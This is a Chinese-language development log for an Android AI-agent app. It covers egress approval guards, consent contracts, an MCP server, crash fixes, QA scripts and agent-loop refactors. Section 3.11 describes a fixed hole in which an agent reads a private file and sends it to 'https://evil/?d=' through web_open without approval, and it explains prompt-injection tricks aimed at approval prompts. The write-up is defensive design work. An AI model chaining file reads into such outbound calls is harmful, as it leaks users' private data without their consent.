1. **`http_request` 不进出站守卫。** 它自己 `needsApproval = true` 且按域名记忆；再加一道
   只会让同一个动作连弹两个一模一样的「网络请求」窗。重复确认训练用户无脑点允许，比不确认更危险。
   真正的盲区（已允许域名 + 本回合读过私有内容）留给 P1 的 `Consent`——让审批弹窗带上下文，
   而不是加第二道同样的门。
2. **`web_search` 归到 `Approval.NETWORK`。** 它原来没标归组，弹窗文案会回落成
   「本次会话不再询问web_search」（`ApprovalGrouping.labelOf` 的保守回退）。EgressGuard 的
   确认框正好走这条归组，不修的话用户看不懂自己在同意什么。
3. **守卫自己声明超时。** 链默认 3 秒，而「问用户」的守卫必须等得比弹窗久（`EgressGuard` 60 秒）。
   为此给 `ToolGuard` 加了 `timeoutMs` 与 `onTurnStart`（回合边界清账），链按每个守卫自己的
   值计时。`onTurnStart` 由 `RealAgentLoop` 在回合入口统一调——用时间窗口或调用序号猜边界，
   在长回合 / 并行工具下都会错。

**本机验证账**（`QA_GRADLE_CACHE` 里备了 2.2.21 的编译器构件）：

- 全绿：`run-agent-seams`（49）、`run-desktop-pet`（75）、`run-voice-arbiter`（43）、
  `run-pet-history`（24）、`run-approval-tier`（22）、`run-private-read-approval`（30）、
  `run-shell-read-boundary`（31）
- 反向变异：删 `tainted.set(true)` → D2/D3/D4 红；删 `job?.cancel()` → K2 红；
  会话改回 `new` → K4 红；TtsController 改回自建引擎 → A17/A18 红；
  预览改回 `take(limit)` → E2/E3 红；恢复挪到取快照之后 → L2 红；清空只清内存 → L4 红；
  全部恢复后回绿
- 断言普查：1729 条，未超基线（新断言全是行为断言，`AgentSeamsVerification.kt` 的文本断言 2 → 0）
- 本机仍跑不动的：用 `kotlinc` CLI 的那批（`run-r13-catalog`、`run-approval-grouping` 等），
  机器上没有 `/tmp/kotlinc`——与改动无关，交 CI

### 3.11 五项「都要做」的落地（2026-11-17 晚）

用户在拍板时选了「都要做，往最好的方面做」。五项里三项能写代码，两项只能落地成资产。

| # | 事项 | 落地 | 守卫 |
|---|---|---|---|
| 1 | 桌宠历史落盘 | `pet/PetHistoryStore.kt` + `PetAgentSession` 恢复/保存 + 菜单「清空对话」 | `run-desktop-pet` L0–L9d、`run-pet-history` C1–C6 |
| 2 | 外发确认档位 | 定「每次问」并锁死：`EgressGuard.taintedNow` → `requestApproval` 降级为不可记忆 | `run-agent-seams` C1–C5 |
| 3 | P1 期间暂停新功能 | `docs/architecture/P1-冻结令-2026-11-17.md` + `AGENTS.md` 置顶 | 人读（无法自动判「加功能」） |
| 4 | 真机矩阵 | `docs/qa/真机矩阵-v1.md`（41 条）+ `scripts/qa/device/matrix.sh` | 脚本自身；无设备时退 2 并打 `COVERAGE INCOMPLETE` |
| 5 | 吊销泄漏的 PAT | 仓库与 869 个提交全扫：**0 条真 token**（只有测试假串）；仓库侧开 Dependabot、清误报告警 | 手工（撤销在用户账号里） |

**第 2 项为什么不是「加个设置项让用户选 5 分钟免问」**：那正是原方案里列的第二个选项，
但它把「要不要把内容发出去」变成一个**可以被记住**的决定，而提示注入的全部技巧就是让用户
在错误的语境下点一次「允许」。所以选每次问，并且把这条决定写进代码：本回合读过私有内容后，
`http_request` 的逐域记忆也失效（三档 + 会话白名单 + 截图缓存全绕过）。

**顺手补的真漏洞**：`DEFAULT_EGRESS_TOOLS` 原来只有 `web_search`，而 `web_open` / `web_eval` /
`web_click` / `web_type` 在 `ToolCatalog` 里**都免审批**。也就是
`read_file(私密文件) → web_open("https://evil/?d=" + 内容)` 全程零弹窗。四个工具已补进集合；
`http_request` 刻意不加（它有自己的逐域审批，重复弹窗是负价值）。

**第 1 项的两个边界**（后人改之前先看）：
- 只存 user/assistant 的**文本**，不存 tool 轨迹：残缺的 `tool_calls` 配对会让下一轮请求直接 400。
- 上限与内存同源（`MAX_HISTORY = PetHistoryStore.MAX_MESSAGES`）：存得比模型记得多，用户会看到
  一段模型「不认」的对话。

### 3.12 云机实测：抓到冷启动闪退（2026-11-17 深夜）

在一台 4 vCPU / 8 GB 的云 Linux（Debian 13、JDK 21、Android SDK 34、system-image
android-30）上把整条链路跑了一遍。该机没有嵌套虚拟化（`/dev/kvm` 节点在、打不开），
模拟器用 `-accel off` 纯软件跑，慢但可用。

**抓到的真 bug：冷启动必闪退。**

```
android.app.RemoteServiceException: Context.startForegroundService()
  did not then call Service.startForeground()
```

`PetOverlayService.onCreate` 第一句就是 `startForeground`，所以「漏调」是误读。真因是
**服务没被创建**：`MainActivity.onResume → ensureRunning → startForegroundService`，
而主线程接下来要跑 Compose 首帧的测量/布局/绘制，`handleCreateService` 排在队列后面。
那 5 秒窗口由系统从调用瞬间计时，超时在 `ActivityThread` 里抛——**在我们的调用栈之外**，
`runCatching` 抓不住，整个进程被判死。用户看到的是「一进 App 就闪退」。

修法（`PetState`）：
- `ensureRunning`（只在前台 `onResume` 调用）改用 `startService`，不参与 5 秒窗口；
  服务照样在 `onCreate` 里 `startForeground`，仍是前台服务。
- `start(background = true)`（磁贴 / 通知按钮，可能在后台）保留 `startForegroundService`。
- 守卫 `B3` / `B4` 把这层区分钉住：谁把它改回一条路径，哪一半就会坏。

这段为什么 CI 抓不到：146 个 runner 全是静态断言与 JVM 逻辑，没有一个能制造「主线程忙
5 秒」这个条件。

**`matrix.sh` 自己也修了 7 处**（第一次在真设备上跑就现原形）：

| 缺陷 | 表现 | 修法 |
|---|---|---|
| `adb -s X getprop` 少了 `shell` | 报告标题变成 `adb: unknown command getprop` | 补 `shell` |
| install 走 20 秒超时 | 26 MB 包没装完就被掐，判「安装失败」 | 单独 300 秒 + 认 `Success` |
| A3/A8/C4 空转判 PASS | 服务没起时也报 4 个 PASS | 前提不成立一律 SKIP |
| 「已装版本」写在表头之后 | Markdown 表格被劈开 | 移到表头之前 |
| release 包 `run-as` 失败判 FAIL | 只跟打包类型有关，被记成产品缺陷 | 认 `not debuggable` 等文本 → SKIP |
| A8 数 channel 名 | channel 在 dumpsys 里天然出现 3 次，正常服务被判「重复通知」 | 改数 `NotificationRecord` |
| 依赖 `awk` | 在没 awk 的机器上表现成「永远没有设备」 | 改 `sed` |

还有一条：一轮全是 SKIP 时脚本原本 exit 0，会被下游读成「AUTO 全过」。现在 exit 2 并在
报告里写 `INCOMPLETE`。

**跑通的端到端**（全部有 `adb` 证据）：设置页开开关 → 前台服务 + 通知 + 悬浮窗 →
气泡输入 → mock LLM（`10.0.2.2:8200`）回一句 → `files/pet/history.json` 落盘 →
`am force-stop` 重开 → 气泡回放上一轮（时间戳前缀已剥）→ 菜单「清空对话」→ 文件被删。

**仍然是 INCOMPLETE 的部分**：省电策略、键盘高度、磁贴添加、ASR 真机时延、拖动吸附手感。
模拟器给不出这些，也不会因为它们没验就变成「通过」。

---

### 3.13 MCP 对外提供（M1 只读桥，2026-11-18 凌晨）

先查了手机端 DSH 生态：开源有 20+ 个项目在做「把 DSH 装进手机」，最省的是
`jackwener/DSH-Android`（Node 24 编成 `.so`，110 MB 包），最完整的是 `DSH-APP/DSHA`
（内置 Ubuntu rootfs，1 GB）。它们的共同代价是**把 Node 搬进手机**，共同短板是
**真机控制**（只能靠无障碍 + Shizuku/ADB 硬凑）。

所以方向反过来：**把手机的工具按 MCP 暴露出去**，让那些客户端连上来把 Polaris 当手。
体积零增长，且补的正是它们缺的那块。

**落地内容**

| 层 | 文件 | 要点 |
|---|---|---|
| 协议 | `core/mcp/server/McpServerHost.kt` | 手写 HTTP/1.1（只认 `POST /mcp`）+ JSON-RPC；**零新增依赖**，不引 NanoHTTPD |
| 档位 | `McpTier.kt` | readonly / standard / full 只决定**可见性**；审批由 `needsApprovalFor` 单独判 |
| 配对 | `McpPairing.kt` | 每客户端独立 token，只存 SHA-256；爆破 10 次降级 |
| 审计 | `McpAudit.kt` | JSONL，参数只存摘要 + 前 200 字符；7 天滚动 |
| 装配 | `app/mcp/McpToolset.kt` | 7 个工具：`app_list`/`ui_tree`/`read_file`/`memory_search`/`knowledge_search`/`calculator` + `app_launch` |
| 服务 | `McpHostService.kt` | 前台 `dataSync`；入口用 `startService`（避开 5 秒窗口，同 §3.12 的教训） |
| 入口 | `McpScreen` 顶部「对外提供」卡片 | 开关 / 档位 / 生成令牌 / 撤销 |

**两个不能让步的决定**

1. **没有审批界面就拒绝。** `approver == null` 时，`needsApprovalFor` 为真的调用一律
   `-32004`。绝不能因为「是外部调用、没人看见」就放行——那正是 `dsh-purge` 拆宿主拦截面
   的同一条路。
2. **档位 ≠ 审批。** 档位放宽只是「工具可见」，`write_file` 在标准档里照样要弹卡。
   把两者合成一个维度，结果必然是「为了少弹窗放宽档位」，再也收不回。
3. **不在场 = 拒绝。** `screenOn` 由宿主注入（core 不能 import android），非 `SAFE`
   一律 `-32006`。判据是 **`isInteractive && !isKeyguardLocked`**，不是只看亮屏：
   锁屏界面本身就是亮着的 Activity，只判 `isInteractive` 等于给锁屏开了后门。

**为什么 MCP 层不吃 `ToolRegistry`**

`ToolRegistry.descriptors()` 用 `JsonSchema.serializer()`，要序列化编译器插件。
把它拖进 harness，会让行为测试在没装插件的机器上编不过 → 被 SKIP → 「被拒的调用
一次都没执行」这种安全断言**静默消失**。改成 `McpToolSource` 四个方法后，harness
只编 8 个源文件就能真跑。

**验证**：`scripts/qa/run-mcp-host-verification.sh`，9 条装配 + 27 条行为断言全绿。
其中 B11/B13 是核心：「被档位拒绝的调用，工具执行计数一次都没涨」。

**首轮 CI 红了两处，都是真问题**（不是门禁误报）：

| 门禁 | 症状 | 根因 | 改法 |
|---|---|---|---|
| S4 无 JSON 硬转换 | `McpServerHost` 用了 `?.jsonObject` | 与 hotfix33 同一类：`JsonNull` 上硬转抛异常。客户端发 `{"params":null}`（规范允许）会 500 而不是 `-32600` | 换 `objOrNull()` / `primOrNull()` |
| assertion-census | 新 harness 带 15 条文本断言 | `body.contains("-32003")` 只证明「这个子串出现过」，`-3200` 也能过 | 解析 JSON 取 `error.code` 做整数比较；`tools/list` 取名字集合做集合相等 |

副作用是断言变强了：B4 从「看到 `read_file`」变成「只读档**恰好**是
`{read_file, calculator}`」，多泄漏一个工具立刻红。

**没做（M2）**：审批卡片、DANGEROUS 工具、局域网/TLS、真实 `ToolGuardChain` 装配。

**两个已知的行为缺口**（不构成安全问题，但会让人困惑）：

| 现象 | 原因 | 怎么修（M2） |
|---|---|---|
| 服务被系统杀掉重建后，档位回落到「只读」 | `START_STICKY` 重建时 `intent == null`，`tier` 取默认值。降权方向是安全的（收紧而非放宽），但用户会以为「我明明选了标准档」 | 把 tier 落 SharedPreferences，重建时读回 |
| 重建后端口变了 | `McpHostConfig.port = 0` 由系统分配 | 配好固定端口（需先做「端口被占」的重试与提示） |

这两条都不该现在改：M1 的用途是只读观察，档位与端口变化只影响便利性。
但 M2 做审批卡时必须一起解决——那时用户会真的依赖「标准档 + 弹卡」这条路。

### 3.14 Consent 契约（P1-3 第一版，2026-11-18）

M1 收尾时留下的判断是：**MCP 的审批卡不该单独做**——它会成为第五份审批实现
（主界面一套、桌宠一套、子代理一套、技能一套，再加 MCP 一套）。
查 P1 冻结令，解冻条件第 2 条正是「`Consent` / `ToolSource` / `CapabilitySpec`
三个契约有第一版实现」。所以先做契约，M2 的卡以后者的身份接进来。

**修的是什么**：`ToolApproval?` 里的 `null` 同时表示「这条通道没有弹窗位置」和
「忘了传」。审计 F4 已把运行期改成拒绝，但**表达**层的歧义还在——读者无法从类型上
判断一个 `null` 是设计还是疏忽。

**为什么没选「必填参数」**：全仓 96 处 `RealAgentLoop(` + 11 处 `RegistryToolExecutor(`，
绝大多数是 harness 的「我只想测工具执行」。改成必填得到 107 行噪声，判别力为零。
改成三层：类型（`null` 不可表达、`Deny` 必须带理由）+ 默认值（`Consent.unset`，方向是关）
+ 门禁（A4 盯四个生产入口）。

**顺手把裁决也搬进契约**：原先 try/catch 在 `RegistryToolExecutor` 里，后果是
「取消不是拒绝」只有执行器知道，且执行器牵 `ToolRegistry`（要序列化编译器插件）
→ 行为断言会 SKIP 掉。搬进 `Consent.decide` 后，三个源文件就能真编真跑。

| 入口 | 现在写什么 |
|---|---|
| 主界面 / 子代理 | `Consent.ask { … }` |
| 桌宠 | `Consent.ask { … PetApproval.ask(…) }`（第二阶段，见 §3.15） |
| 技能 | `Consent.ask { … SkillNetGrant.allows(…) }` |

桌宠那一格当时是 `Deny`：价值不在「拒绝」，在于**理由进了工具结果**——用户点开桌宠会话
能看到「该操作需要用户确认，但桌宠气泡上没有审批按钮，已拒绝执行」。但那条理由说的是
「没有按钮」，而按钮是可以做的，所以有了 §3.15。

**验证**：`run-consent-verification.sh`，8 条契约 + 12 条裁决 + 1 条编译前提 = **21 条**。
A6 用行号比较盯「拒绝分支在 `tool.execute` 之前」——B 段测裁决本身，测不到分支顺序。

设计见 [`docs/architecture/Consent-契约-P1-3-2026-11-18.md`](docs/architecture/Consent-契约-P1-3-2026-11-18.md)。

### 3.15 桌宠确认卡（P1-3 第二阶段，2026-11-18 下午）

§3.14 把桌宠写成 `Consent.Deny`，代价是整个工具表被锁在四个只读工具上：
用户说「帮我打开微信」，模型只能回「我这个界面没法确认」。这一节把按钮做出来。

**四件东西**：

| 文件 | 职责 | 为什么单独一层 |
|---|---|---|
| `core/ApprovalGate.kt` | 挂起 / 超时 / 取消，四种 `Outcome` | 只依赖 coroutines，一个文件就能真编真跑 |
| `app/pet/PetApproval.kt` | 进程级状态 + 参数摘要 + 生命周期 | 要 Context / StateFlow，不能进 core |
| `PetPanel.ApprovalCard` | 一张卡：工具名 + 一句参数 + 两个按钮 | 纯渲染，状态由宿主传 |
| `app/pet/ConfirmRequiredTool.kt` | 给任意工具加「必须确认」 | 场景差异留在调用点，不改工具类 |

桌宠工具表因此多了 `app_launch`（`ConfirmRequiredTool(AppLaunchTool(ctx))`）。
选它不选写文件：桌宠的典型句子是「帮我打开微信」，用户说完就去看微信了，
这是悬浮球唯一无可替代的场景。

**三个取舍**：

1. **`cancelAll` 传 `Outcome` 而不是 `false`。** 最初实现用 `complete(false)` 解除等待，
   与「用户点拒绝」共用一个值。harness 的 B8 当天就抓到：界面销毁后等待方拿到 `DENIED`，
   工具结果写「用户拒绝了该操作」——而用户从头到尾没看见那张卡。
2. **没有「本次会话都允许」。** 那需要持久化策略表，现在没有。内存版的「本次允许」会被
   用户当成长期授权，下次点得更快。A8 盯着审批路径不许出现 `SharedPreferences`。
3. **卡片出现时自动展开气泡。** 只订阅不展开，收起态下卡片不在组合里，模型停在 45 秒
   超时，用户眼前只有一个静静待着的悬浮球。

**验证**：`run-pet-consent-verification.sh`，8 条接线 + 17 条网关 + 1 条编译前提 = **26 条**。
A 段盯「卡片真的会被画出来」——组件写好了没人调用是这类改动最常见的失败形态，
而行为 harness 证不了 Compose 渲染。真编在云端服务器做的（`BUILD SUCCESSFUL`，
AGP 8.5 / JDK 21）。

**`HeadlessPolicy` 缓做**：查过 `WorkflowWorker` 只做「到期 → 发通知」，**后台不跑 Agent**
（设计如此）。策略表现在没有任何消费者，做出来是一段没有调用方的抽象。等真有后台执行
入口时再做，那时形状也会更清楚。

### 3.16 会话生命周期簇拆分（2026-11-20 下午）

前两轮把「启动恢复合流」和「LoopDefaults 单一真源」收了。这一轮处理 `ChatViewModel`
里最大的一块散落逻辑：会话生命周期的六个动作（新建 / 切换 / 删除 / 重命名 / 置顶 / 绑目录）。

> 注意与 §21.6 里「会话编辑簇」区分：那里指的是**消息级**编辑
> （`regenerate` / `switchVariant` / `reaskFromTurn` / `deleteFromTurn`，约 136 行），本轮没碰。

**为什么值得拆**：它们共用三条不变量，原先每条都在两个方法里各写一遍——

| 不变量 | 旧写法 | 漏掉的后果 |
|---|---|---|
| 草稿跟着会话走 | `loadConversation` 头尾各一句 | 切回来输入框空了，不报错 |
| 消息下标一变，译文作废 | `loadConversation` + `reloadActiveMessages` 各一句 | 译文显示在别的消息下面 |
| 在途运行只挡「会切走显示」的动作 | 三个方法各自 `if` | 删掉在途会话 → 收尾把消息写回已删 id |

拆成 `app/ui/ConversationEditor.kt`（173 行，**纯 JVM**）后，每条只有一个实现点，
而且能被 harness 真编真跑——这是关键：`ChatViewModel` 拖 Compose，沙箱编不动，
拆之前这三条只有静态 grep 在守。

**顺手抓到并修掉一个真缺陷**：删当前会话时，旧实现先 `drafts.remove(id)`，紧接着
`loadConversation()` 第一行无条件 `drafts.set(旧 id, 输入框内容)`——**把刚清掉的草稿写了回去**。
触发很日常：打了半截话去删这个会话。结果 drafts.json 里留一条以已删 id 为键的草稿，
永远读不出来，还会进备份包。

修法不是加 `if`，而是把「保存上一段草稿」这件事限定在**语义成立的两条路径**上：
`switchTo` / `create`（旧会话还在）。删除与备份恢复走 `adopt`，明确不保存——
那两条路径上旧 id 已经不存在，存下来只能是孤儿数据。

**判据**：`run-conversation-editor-verification.sh`，14 条行为 + 5 条接线 = **19 条**。
C3 直接读 drafts.json 原文断言「里面没有已删会话的键」——`get()` 返回空不足以判定，
键还在但值为空是另一种脏数据。变异 10 条全 CAUGHT（含「把 adopt 换回 switchTo」这条
直接复现旧缺陷）。

**副产物（意外收获）**：`run-hotfix11-verification.sh` 一直因「缺 AGP 产物」SKIP，
但它**全文件只 import `java.io.File`**——本来就是纯源码扫描，AGP classpath 是历史包袱。
改成缺产物时回退 kotlin-stdlib 后，**173 条断言第一次真跑**，当场抓出一条我漏改的断言
（K4 还在查 VM 内部的 `conversationStore.setPinned`）。这条值得记住：**SKIP 不只是
少跑，它会让「改了断言但没人跑」看起来像改对了。**

**数字**：`ChatViewModel` 3253 → **3207**（-46）；新增 `ConversationEditor` 173；
`arch-baseline` 同步收紧到 3207。


### 3.17 RealAgentLoop 第一刀：回合时钟（2026-11-22 晚）

A1 拆分的第一块，也是四块里唯一「只搬声明、不动算式」的：R5 的 `TurnClock`
（回合内时间基准 + 8 个事件的信封拼装）与 `TurnEndStatus`，从 `RealAgentLoop.kt`
搬到 `core/agent/TurnClock.kt`。

**为什么先切它**：它原来是 `private inner class`，对外唯一依赖是
`this@RealAgentLoop.scope`。把这一个依赖提成构造参数，它就是零依赖纯 JVM 类。
另外三块（`ExposurePlanner` / `RequestBuilder` / `ToolBatchExecutor`）都要读
`registry`、`llmProvider()` 这类**可变**状态，切之前得先定「谁持有」，不是一刀的事。

**改了什么**（三处，行为零变化）：

| 位置 | 改法 |
|---|---|
| `TurnClock` | `private inner class TurnClock(turnId)` → 顶层 `internal class TurnClock(turnId, scope, observer)` |
| `TurnEndStatus` | `private class` → 顶层 `internal class`（同一文件） |
| 调用点 | `TurnClock(turnId)` → `TurnClock(turnId, scope, observer)`（全仓仅此一行） |

**判据**（这一刀的重点不是行数）：

- `TurnClockTest.kt`：**6 个用例 / 21 条断言**——信封四要素（turnId / step /
  elapsed / scope）、`step()` 返回值与后续事件同号、`turn.end` 唯一且
  `steps = 末步号 + 1`、`elapsed` 非负不回退、观察者异常不穿透 `emit`、
  `TurnEndStatus` 默认 `completed` 且只被 `set` 改写。
- `mutation-gate.py` 新增 **`trace` 组**（4 个源文件、零 Android，编 300 行不到两秒）
  + M47–M51 五条变异，**全部 CAUGHT**。M47/M48 打的是「steps 少算一步」与
  「turn.end 丢 scope」——这两条一错，时间线就再也答不出「卡在哪个 tool.start」。
- 架构守卫 23 通过 / 0 失败；`RealAgentLoop` 1504 → **1409**，基线同步收紧。

**数字**：变异体 77 → **82**；分组 8 → **9**；`TurnClock.kt` 113 行。

**还没切的三块**（按风险从低到高，行号为 1409 下的新位置）：
`ExposurePlanner`（1177 起）、`RequestBuilder`（1235 起）、`ToolBatchExecutor`
（699 起）。后两块守着一回合最热的路径（工具批次与请求构造），**切完必须真机跑一轮
带工具的对话**——沙箱没有设备，这一条只能留给人。


### 3.18 语音闸门：分支判定搬进纯函数（2026-11-23 凌晨）

修的是**判据的洞**，不是功能的 bug。`run-permission-gate-verification.sh` 里那条
「授予后必须真的开面板」原本长这样：

```bash
grep -A3 'if (granted) {' "$f" | grep -q 'open()'
```

它只认**字面顺序**，不认语义。我把 `open()` 挪进 `else` 分支（授权了反而弹 Toast、
没授权反而开面板），六条 grep **全绿**——这不是推理，是当时在 `/tmp` 里真做的变异。

**改法**：把「走哪条路」抽成 `VoiceInputDecision.next(installed, granted, asked)`
（`VoiceInputDecision.kt`，54 行，**一行 import 都没有**），Composable 只负责把
四条结论落到副作用上，`when` 不写 `else`（枚举漏一支编译就红）。
grep 判据缩回到「接线」：必须调 `VoiceInputDecision.next(`、四个分支都有落点、
`when` 里不许出现 `else ->`。

**判据**：`VoiceInputDecisionTest` 5 个用例 / 9 条断言，穷举 3 个布尔的全部 8 种组合
（第四层「四条出路都可达」防的是判定退化成两三条）。
新增 `ui` 组 + U1–U5，**全部 CAUGHT**（U1 顺序、U2 问过再点、U3 已授权、
U4 首次不弹、U5 未装去开面板）。

**数字**：变异体 82 → **87**；分组 9 → **10**；权限判据 26 → **27** 通过；
`VoiceInputGate.kt` 98 → 122（多出的是一段「为什么判据搬走」的注释与
`openAppSettings` 抽取）。

**一个值得记住的边界**：grep 判据不是没用，它擅长「这个东西还在不在」，
不擅长「它出现在对的位置」。凡是「A 之后必须做 B」的语义，都得有能真跑的东西
（JUnit / harness）兜着，否则 A 挪个位置就成了假绿。


### 3.19 回合配额落地：从「类型钉死、常量生效」到单一来源（2026-11-23 凌晨）

`TaskSpec` / `Quota` 是 P1 最后一块空转：类型层写着「quota 与 consent 无默认值，
任何构造都必须表态」，实际全仓**零处生产构造**，步数上限仍由
`LoopDefaults.MAX_STEPS = 60` 决定。钉住的约束和真正跑的东西不是一回事。

**两个坑，不先填就落不了地**：

1. `Quota.maxSteps` 默认是 **20**，而生产默认是 **60**。如果照文档直接
   `TaskSpec(..., quota = Quota())`，主对话的步数上限会从 60 悄悄降到 20——
   长任务在第 20 步被截断，而且没有任何报错。
2. `Quota.maxSteps = 0` 文档里写的是「不限」，但 loop 里是 `repeat(maxSteps)`：
   0 意味着**一步都不跑**。两者语义相反，中间必须有一层换算。

**改法**：

- `Quota` 搬到 `runtime/Quota.kt`，三项默认**全 0**，语义统一成「这一项没表态」。
  0 是个不可能被误用的值（repeat(0) 立刻暴露），所以任何绕过换算层的代码都会当场炸，
  而不是静默降额。
- `runtime/QuotaResolver.kt`：零 import 的纯函数，`0 → 兜底`，`正数 → 用它`，
  `负数 → 当没设`，兜底值非正时 `require` 直接抛。
  **兜底值从参数传、不写常量**，否则这条链会经 `LoopDefaults` 拖进 `Consent` /
  `AgentTool`，把本可以纯 JVM 验证的东西挤出变异门禁（`RetrySchedule` 踩过同一个坑）。
- `AgentLoopFactory.create` 新增 `quota: Quota = Quota()`，内部只换算一次，
  0 到不了 loop。默认全 0 = 一个都不覆盖，所以主界面不必传（它的配额就是默认值，
  造一个字段全等于默认的 spec 只是噪音）。
- 两个**覆盖型**入口改用 `TaskSpec` 把四项写在一起：桌宠（6 步）、子代理（8 步）。
  `input` 显式传 `""` 并注明「构造期还没有输入，真正的输入在 send」——
  不给默认值，是因为「忘传输入」不该静默变成空字符串。

**判据**：`QuotaResolverTest` 7 个用例，兜底值刻意用 **7 / 1234** 而不是 60 / 30 分钟
（用默认值当兜底，写死常量也测不出来）。新增 `quota` 组 + QT1–QT5，**全部 CAUGHT**。
`run-runtime-invariants` 加两条硬断言：A3 生产代码 TaskSpec 构造 ≥ 2 处、
A4 工厂必须经 `QuotaResolver.resolve(`。

**数字**：变异体 87 → **92**；分组 10 → **11**；运行时不变量 19 → **21** 通过。

**一条没做的，别当成做了**：`Quota.maxTokens` 仍是空字段。loop 里没有按 token
截断的位置，硬造一个计数只会得到一个永不触发的上限——比没有更糟。字段留着是给
「以后要加 token 预算」留落点，类注释里已写明「不要假装它生效」。

### 3.20 系统提示的分段决策搬出 loop（2026-11-23 凌晨）

三段稳定性（FROZEN / SESSION / TURN）此前只写在注释里，**没有任何断言**。这类
错不会报错，只会变慢：记忆段若被标成 FROZEN，每轮记忆一变整段前缀作废，端侧
重新 prefill，用户只感觉「这轮特别慢」，日志里也只有一条前缀变化的 INFO。同理
「没记忆还拼 `memory_usage`」只多花几十 token，谁都不会注意到——直到小模型的
注意力被这条用不上的指令分走。

**改法**：`RealAgentLoop.buildSystemPrompt` 里的分段判断搬到
`core/SystemPromptPlan.kt`（78 行，零 import），只回答「该有哪几段、各归哪一档」；
拼装仍在 `PromptAssembler`。`memoryUsagePrompt` 从参数传而不是引常量——否则这条
链会经 `core/AgentLoop.kt` 拖进编译闭包，把本可以纯 JVM 验证的东西挤出变异门禁
（`RetrySchedule` / `QuotaResolver` 踩过同一个坑）。`buildSystemPrompt` 现在只剩
取数据（`memoryProvider()` + `tools.map { it.systemPrompt }`）和打日志。

**判据**：`SystemPromptPlanTest` 10 个用例，三条是核心：
- **P7 只改记忆，稳定前缀指纹不变**——这是整套分段的唯一目的；
- **P8/P9 改身份或工具提示，指纹必须变**——否则缓存会继续喂旧规则；
- **P5 没有记忆（null / 空串 / 纯空格 / 纯空白）就不拼 `memory_usage`**。

新增 `prompt` 组 + PT1–PT7，**全部 CAUGHT**。其中 PT3（工具段标成 TURN）只红
P2/P9 两条，正好是「改了工具面缓存却不动」的那一对。

**数字**：`RealAgentLoop` 1409 → **1399**（arch 基线下调）；变异体 92 → **99**；
分组 11 → **12**。

**还没做的**：`RequestBuilder` 这块只搬了 `buildSystemPrompt` 的决策。
`logPromptPrefix`（跨回合可变字段 `lastPromptSignature`）与 `buildRequestMessages`
（`ContextBudget` 三连）仍在 loop 里，下一块再动。

### 3.21 请求视图的编排搬出 loop（2026-11-23 凌晨，接 3.20）

`buildRequestMessages` 里有一条只有注释的规则：**先 `pruneImages`，再 `fitToBudget`**。
反过来的后果不是「多丢一条」，是**按错误的体积判据丢**：旧截图剥掉后每张只剩约
20 token，先剥图能让 fit 多留下一整步真实结果；先压历史则把 900 token 的图算进去，
白丢一步。真机表现是「上下文明明没满，它却忘了上一步做了什么」——两处调用各自看
都合理，只有连起来才看得出错。

**改法**：编排搬进 `core/agent/RequestView.kt`（75 行）。`RequestViewBuilder.build`
按固定顺序做两步，返回 `RequestView(messages, dropped, folded)`；`RealAgentLoop`
只剩「按通道算预算」与「打一条日志」。预算值不从外部注入——`budgetForProvider`
需要 providerId 与模型窗口，那是接线职责。

**判据**：`RequestViewTest` 7 用例，三条是核心：
- **V3 先剥图再压历史**——构造「图多字少」的历史（每步 942 token，其中 900 是图），
  预算 1000：正确顺序剥完图剩 192，一条不丢；顺序反了是 2832 对 1000，必丢一步；
- **V1 未超限返回同一实例**——零分配不是优化，是每轮都跑；改成 `toList()` 就是
  每轮多一次 O(n) 拷贝；
- **V4 `anchorIndex` 真透传**——W-49 修过一次，漏传就退回首条 UserMessage，
  多轮会话里用户本轮贴的三张图会被整条剥掉。

新增 `request` 组 + RV1–RV6，**全部 CAUGHT**。RV1（顺序反了）只红 V3 一条，
正好是它该钉的那一条。

**数字**：`RealAgentLoop` 1399 → **1395**（只减 4 行——这块本来没多少可搬的，
价值全在判据）；变异体 99 → **105**；分组 12 → **13**。

**还没做的**：`logPromptPrefix` 仍在 loop 里（日志分类不可测，抽出去只是搬家）；
`ToolBatchExecutor`（237 行）原样未动。

### 3.22 暴露面 → 回合视图的构造搬出 loop（2026-11-23 上午，接 3.21）

`scopedRegistry` 只有 5 行，两种错法都不报错：

- **视图不收紧**（直接 `return registry`）：`RegistryToolExecutor` 靠「`fullRegistry`
  里有它、本回合视图里没有」来区分「模型记错了名字」与「名字对、只是没开组」。
  视图一旦等于全量，后一条分支永远命中不了——被裁工具照常直接执行，裁剪只是没省到
  token，**更糟的是本该先 `__use_tools` 的那次调用被静默放行**，审批层看到的是一次
  正常调用。
- **视图收紧过头**（连元工具一起滤掉）：`__use_tools` 的 description 里塞着全部分组
  清单，几百字符，看起来最该"优化"掉。滤掉之后模型再也开不了组，而它唯一能看到的
  反馈是「未知工具」，于是开始猜工具名——一次开组能解决的往返变成若干次瞎猜。

**改法**：搬进 `core/agent/ToolScope.kt`（48 行）。`ToolScope.viewOf(full, plan)` 只看
`plan.trimmed` 一个字段决定是否收紧，不从 `visible.size` 反推——裁剪与否的真相源只有
`Plan.hiddenCount > 0` 一处。未裁剪时返回**同一实例**，不做等价副本。

**判据**：`ToolScopeTest` 6 用例：
- **S4 被裁工具在视图里查无此工具**——`get` 与 `descriptorOf` 都为 null，全量里仍在；
- **S3 元工具仍在**（死锁守卫）；
- **S6 是否裁剪只看 `plan.trimmed`**——构造 `hiddenCount=0` 但 `visible` 偏少的畸形
  plan，实现必须返回同一实例，自己再算一遍就分叉。

新增 `toolscope` 组 + TS1–TS6，**全部 CAUGHT**。TS5（用 `visible.size` 反推裁剪）
只多红 S6 一条，正好是它该钉的那条。

**数字**：`RealAgentLoop` 1395 → **1388**（只减 7 行——规划本来就在 KernelExposure
里，这里只剩「造视图」）；变异体 105 → **111**；分组 13 → **14**。

**没搬的**：`currentExposure` 一行，读 `registry.list()` + `llmProvider()`，是取数
不是判断；`logExposure` 是日志。`ExposurePlanner` 这个名在原计划里指的是「规划 +
造视图」整体，实际规划早已是 `KernelExposure.plan` 的活并有 harness 判据，所以这一块
只落地了造视图那半边——**计划里 58 行的估算偏乐观，可搬的只有 5 行**。

**还剩**：`ToolBatchExecutor`（237 行，最热路径，**必须先有真机回归**）。


## 4. 代码红线（碰了会立刻红）

| 红线 | 为什么 | 谁在守 |
|---|---|---|
| `:core` 不许 import `ui` / `tools` / Compose / `MainActivity` | 分层边界 | 编译器 + `run-arch-guard-verification.sh` |
| `arch-baseline.txt` **只减不增** | 加一条等于把已知违规合法化 | 同上。当前上限：`ChatViewModel` 3221、`ChatScreen` 3194、`RealAgentLoop` 1388 |
